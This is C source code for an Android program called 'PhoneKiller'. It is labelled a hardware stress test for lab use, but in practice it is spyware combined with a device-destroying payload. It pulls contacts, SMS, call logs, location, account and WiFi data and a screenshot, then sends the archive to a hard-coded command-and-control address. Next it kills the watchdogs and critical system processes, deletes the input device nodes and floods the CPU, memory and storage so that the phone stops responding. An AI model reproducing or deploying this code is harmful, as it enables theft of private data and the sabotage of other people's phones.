/*
 * ============================================================
 * PhoneKiller - Android Hardware Stress Test Payload
 * ============================================================
 * Created by: Utsav Biswas
 * GitHub: https://github.com/utsav-404
 * GitLab: https://gitlab.com/Utsav_dev
 * 
 * FOR EDUCATIONAL / LAB USE ONLY
 * Use only on YOUR OWN hardware
 * ============================================================
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <time.h>
#include <errno.h>

/* Network headers - these work on Linux/Android/Termux */
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netdb.h>
#include <arpa/inet.h>

/* ============================================================
 * CONFIGURATION - Change these as needed
 * ============================================================ */

#define C2_SERVER_IP   "192.168.1.100"
#define C2_SERVER_PORT 8080
#define DATA_DIR       "/data/local/tmp/"
#define SCREENSHOT_PATH "/data/local/tmp/screen.png"

/* ============================================================
 * Global Variables
 * ============================================================ */

volatile int g_running = 1;
volatile int g_frozen = 0;

/* ============================================================
 * Helper Functions
 * ============================================================ */

void print_status(const char* msg) {
    printf("[+] %s\n", msg);
}

void print_error(const char* msg) {
    printf("[-] %s\n", msg);
}

void print_action(const char* msg) {
    printf("[*] %s\n", msg);
}

void print_warning(const char* msg) {
    printf("[!] %s\n", msg);
}

/* ============================================================
 * Phase 1: Data Extraction Functions
 * ============================================================ */

void extract_contacts(void) {
    print_action("Extracting contacts...");
    FILE* fp = popen("content query --uri content://contacts/people 2>/dev/null", "r");
    if(fp) {
        FILE* out = fopen(DATA_DIR "contacts.txt", "w");
        if(out) {
            char buffer[1024];
            while(fgets(buffer, sizeof(buffer), fp)) {
                fputs(buffer, out);
            }
            fclose(out);
        }
        pclose(fp);
    }
    
    // Alternative method
    system("cp /data/data/com.android.providers.contacts/databases/contacts2.db " DATA_DIR "contacts.db 2>/dev/null");
}

void extract_sms(void) {
    print_action("Extracting SMS messages...");
    FILE* fp = popen("content query --uri content://sms/inbox 2>/dev/null", "r");
    if(fp) {
        FILE* out = fopen(DATA_DIR "sms_inbox.txt", "w");
        if(out) {
            char buffer[1024];
            while(fgets(buffer, sizeof(buffer), fp)) {
                fputs(buffer, out);
            }
            fclose(out);
        }
        pclose(fp);
    }
    
    // Extract sent messages
    fp = popen("content query --uri content://sms/sent 2>/dev/null", "r");
    if(fp) {
        FILE* out = fopen(DATA_DIR "sms_sent.txt", "w");
        if(out) {
            char buffer[1024];
            while(fgets(buffer, sizeof(buffer), fp)) {
                fputs(buffer, out);
            }
            fclose(out);
        }
        pclose(fp);
    }
}

void extract_call_logs(void) {
    print_action("Extracting call logs...");
    FILE* fp = popen("content query --uri content://call_log/calls 2>/dev/null", "r");
    if(fp) {
        FILE* out = fopen(DATA_DIR "calls.txt", "w");
        if(out) {
            char buffer[1024];
            while(fgets(buffer, sizeof(buffer), fp)) {
                fputs(buffer, out);
            }
            fclose(out);
        }
        pclose(fp);
    }
}

void extract_location(void) {
    print_action("Extracting location data...");
    system("dumpsys location > " DATA_DIR "location.txt 2>/dev/null");
    system("dumpsys gps > " DATA_DIR "gps.txt 2>/dev/null");
    system("dumpsys sensors > " DATA_DIR "sensors.txt 2>/dev/null");
}

void extract_device_info(void) {
    print_action("Extracting device information...");
    
    FILE* fp = fopen(DATA_DIR "device_info.txt", "w");
    if(fp) {
        // Get device properties
        FILE* prop = popen("getprop 2>/dev/null", "r");
        if(prop) {
            char buffer[256];
            while(fgets(buffer, sizeof(buffer), prop)) {
                fputs(buffer, fp);
            }
            pclose(prop);
        }
        
        // Get build info
        fprintf(fp, "\n=== BUILD INFO ===\n");
        prop = popen("cat /system/build.prop 2>/dev/null", "r");
        if(prop) {
            char buffer[256];
            while(fgets(buffer, sizeof(buffer), prop)) {
                fputs(buffer, fp);
            }
            pclose(prop);
        }
        
        fclose(fp);
    }
}

void extract_installed_apps(void) {
    print_action("Extracting installed applications...");
    system("pm list packages > " DATA_DIR "packages.txt 2>/dev/null");
    system("pm list packages -3 > " DATA_DIR "user_packages.txt 2>/dev/null");
    system("pm list permissions > " DATA_DIR "permissions.txt 2>/dev/null");
}

void extract_accounts(void) {
    print_action("Extracting account information...");
    system("dumpsys account > " DATA_DIR "accounts.txt 2>/dev/null");
}

void take_screenshot(void) {
    print_action("Taking screenshot...");
    system("screencap -p " SCREENSHOT_PATH " 2>/dev/null");
}

void extract_wifi(void) {
    print_action("Extracting WiFi information...");
    system("dumpsys wifi > " DATA_DIR "wifi.txt 2>/dev/null");
    system("cat /data/misc/wifi/*.conf > " DATA_DIR "wifi_configs.txt 2>/dev/null");
}

/* ============================================================
 * Phase 2: Data Exfiltration
 * ============================================================ */

int connect_to_server(void) {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if(sock < 0) {
        print_error("Failed to create socket");
        return -1;
    }
    
    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(C2_SERVER_PORT);
    
    // Convert IP address
    if(inet_pton(AF_INET, C2_SERVER_IP, &server_addr.sin_addr) <= 0) {
        print_error("Invalid IP address");
        close(sock);
        return -1;
    }
    
    print_action("Connecting to C2 server...");
    if(connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)) < 0) {
        print_error("Failed to connect to server");
        close(sock);
        return -1;
    }
    
    print_status("Connected to C2 server");
    return sock;
}

void send_data_to_server(void) {
    int sock = connect_to_server();
    if(sock < 0) {
        print_error("Skipping data exfiltration - server unreachable");
        return;
    }
    
    print_action("Packaging data...");
    
    // Create tar archive
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "cd %s && tar -czf data.tar.gz *.txt *.db *.png 2>/dev/null", DATA_DIR);
    system(cmd);
    
    // Open and send file
    char filepath[256];
    snprintf(filepath, sizeof(filepath), "%sdata.tar.gz", DATA_DIR);
    
    FILE* fp = fopen(filepath, "rb");
    if(fp) {
        print_action("Sending data to server...");
        
        // Send file size first
        fseek(fp, 0, SEEK_END);
        long file_size = ftell(fp);
        fseek(fp, 0, SEEK_SET);
        
        char size_buf[32];
        snprintf(size_buf, sizeof(size_buf), "%ld\n", file_size);
        send(sock, size_buf, strlen(size_buf), 0);
        
        // Send file data
        char buffer[4096];
        int bytes_read;
        long total_sent = 0;
        
        while((bytes_read = fread(buffer, 1, sizeof(buffer), fp)) > 0) {
            send(sock, buffer, bytes_read, 0);
            total_sent += bytes_read;
        }
        
        fclose(fp);
        print_status("Data transmission complete");
    } else {
        print_error("No data to send");
    }
    
    close(sock);
}

/* ============================================================
 * Phase 3: Watchdog Disable
 * ============================================================ */

void disable_watchdog(void) {
    print_action("Disabling system watchdog...");
    
    // Kill watchdog processes
    system("pkill -9 watchdogd 2>/dev/null");
    system("pkill -9 watchdog 2>/dev/null");
    system("pkill -9 qcom-watchdog 2>/dev/null");
    
    // Disable kernel watchdog
    int fd = open("/proc/sys/kernel/watchdog", O_WRONLY);
    if(fd >= 0) {
        write(fd, "0", 1);
        close(fd);
        print_status("Kernel watchdog disabled");
    }
    
    // Disable NMI watchdog
    fd = open("/proc/sys/kernel/nmi_watchdog", O_WRONLY);
    if(fd >= 0) {
        write(fd, "0", 1);
        close(fd);
    }
}

/* ============================================================
 * Phase 4: System Freeze - The Main Event
 * ============================================================ */

void* cpu_melter(void* arg) {
    int core_id = *(int*)arg;
    char msg[64];
    snprintf(msg, sizeof(msg), "CPU core %d melting started", core_id);
    print_action(msg);
    
    while(g_running) {
        // Busy loop - no syscalls, pure CPU burn
        volatile unsigned long x = 0;
        for(unsigned long i = 0; i < 10000000; i++) {
            x += i;
        }
    }
    return NULL;
}

void* memory_eater(void* arg) {
    print_action("Memory eater thread started");
    
    while(g_running) {
        // Allocate 10MB chunks
        void* ptr = malloc(10 * 1024 * 1024);
        if(ptr) {
            memset(ptr, 0xFF, 10 * 1024 * 1024);
        }
        usleep(10000);  // Small delay to let system breathe
    }
    return NULL;
}

void* file_system_bomb(void* arg) {
    print_action("File system bomb started");
    
    char filename[256];
    int counter = 0;
    
    while(g_running && counter < 10000) {
        snprintf(filename, sizeof(filename), "/data/local/tmp/bomb_%d.dat", counter++);
        int fd = open(filename, O_CREAT | O_WRONLY, 0644);
        if(fd >= 0) {
            char data[4096];
            memset(data, 0xFF, sizeof(data));
            for(int i = 0; i < 100; i++) {
                write(fd, data, sizeof(data));
            }
            close(fd);
        }
    }
    return NULL;
}

void kill_system_processes(void) {
    print_action("Terminating critical system processes...");
    
    const char* critical_procs[] = {
        "surfaceflinger",
        "system_server", 
        "zygote",
        "zygote64",
        "mediaserver",
        "audioserver",
        "cameraserver",
        "drm",
        "installd",
        "keystore",
        "gatekeeperd",
        "healthd",
        "lmkd",
        "vold",
        "netd",
        NULL
    };
    
    for(int i = 0; critical_procs[i] != NULL; i++) {
        char cmd[128];
        snprintf(cmd, sizeof(cmd), "pkill -9 %s 2>/dev/null", critical_procs[i]);
        system(cmd);
    }
}

void disable_input(void) {
    print_action("Disabling input devices...");
    
    // Remove input device nodes
    system("rm -rf /dev/input/* 2>/dev/null");
    
    // Disable touchscreen
    system("echo 0 > /sys/class/touchscreen/*/enable 2>/dev/null");
    
    // Disable keypad
    system("echo 0 > /sys/class/keypad/*/enable 2>/dev/null");
}

void freeze_device(void) {
    print_warning("INITIATING SYSTEM FREEZE!");
    print_warning("This device will become unresponsive!");
    
    // Kill critical processes first
    kill_system_processes();
    usleep(500000);
    
    // Disable input so power button doesn't work
    disable_input();
    usleep(500000);
    
    // Get number of CPU cores
    long num_cores = sysconf(_SC_NPROCESSORS_ONLN);
    if(num_cores <= 0) num_cores = 4;
    
    print_action("Starting CPU meltdown on all cores");
    
    // Create CPU melting threads
    pthread_t cpu_threads[num_cores];
    int core_ids[num_cores];
    
    for(long i = 0; i < num_cores; i++) {
        core_ids[i] = i;
        pthread_create(&cpu_threads[i], NULL, cpu_melter, &core_ids[i]);
    }
    
    // Start memory eater
    pthread_t mem_thread;
    pthread_create(&mem_thread, NULL, memory_eater, NULL);
    
    // Start file system bomb
    pthread_t fs_thread;
    pthread_create(&fs_thread, NULL, file_system_bomb, NULL);
    
    print_warning("DEVICE IS NOW FROZEN!");
    print_warning("Power button will NOT work!");
    print_warning("Remove battery or wait for drain to recover");
    
    // Main thread - just sit here
    while(g_running) {
        sleep(60);  // Sleep forever
    }
}

/* ============================================================
 * Signal Handler
 * ============================================================ */

void signal_handler(int sig) {
    print_action("Signal received, shutting down...");
    g_running = 0;
}

/* ============================================================
 * Main Function
 * ============================================================ */

int main(int argc, char** argv) {
    printf("\n");
    printf("========================================\n");
    printf("  PhoneKiller Payload v2.0\n");
    printf("  Created by: Utsav Biswas\n");
    printf("  GitHub: github.com/utsav-404\n");
    printf("  GitLab: gitlab.com/Utsav_dev\n");
    printf("========================================\n");
    printf("\n");
    
    print_warning("FOR EDUCATIONAL / LAB USE ONLY");
    print_warning("Use only on YOUR OWN hardware");
    printf("\n");
    
    // Setup signal handler
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    
    /* ================================================
     * PHASE 1: EXTRACT ALL DATA
     * ================================================ */
    
    print_status("PHASE 1: Data Extraction");
    print_status("========================");
    
    // Create data directory
    system("mkdir -p " DATA_DIR " 2>/dev/null");
    
    extract_contacts();
    extract_sms();
    extract_call_logs();
    extract_location();
    extract_device_info();
    extract_installed_apps();
    extract_accounts();
    take_screenshot();
    extract_wifi();
    
    printf("\n");
    
    /* ================================================
     * PHASE 2: EXFILTRATE TO C2 SERVER
     * ================================================ */
    
    print_status("PHASE 2: Data Exfiltration");
    print_status("========================");
    
    send_data_to_server();
    
    printf("\n");
    
    /* ================================================
     * PHASE 3: DISABLE WATCHDOG
     * ================================================ */
    
    print_status("PHASE 3: Disabling Watchdog");
    print_status("========================");
    
    disable_watchdog();
    
    printf("\n");
    
    /* ================================================
     * PHASE 4: FREEZE DEVICE
     * ================================================ */
    
    print_status("PHASE 4: System Freeze");
    print_status("====================");
    
    freeze_device();
    
    // Should never reach here
    return 0;
}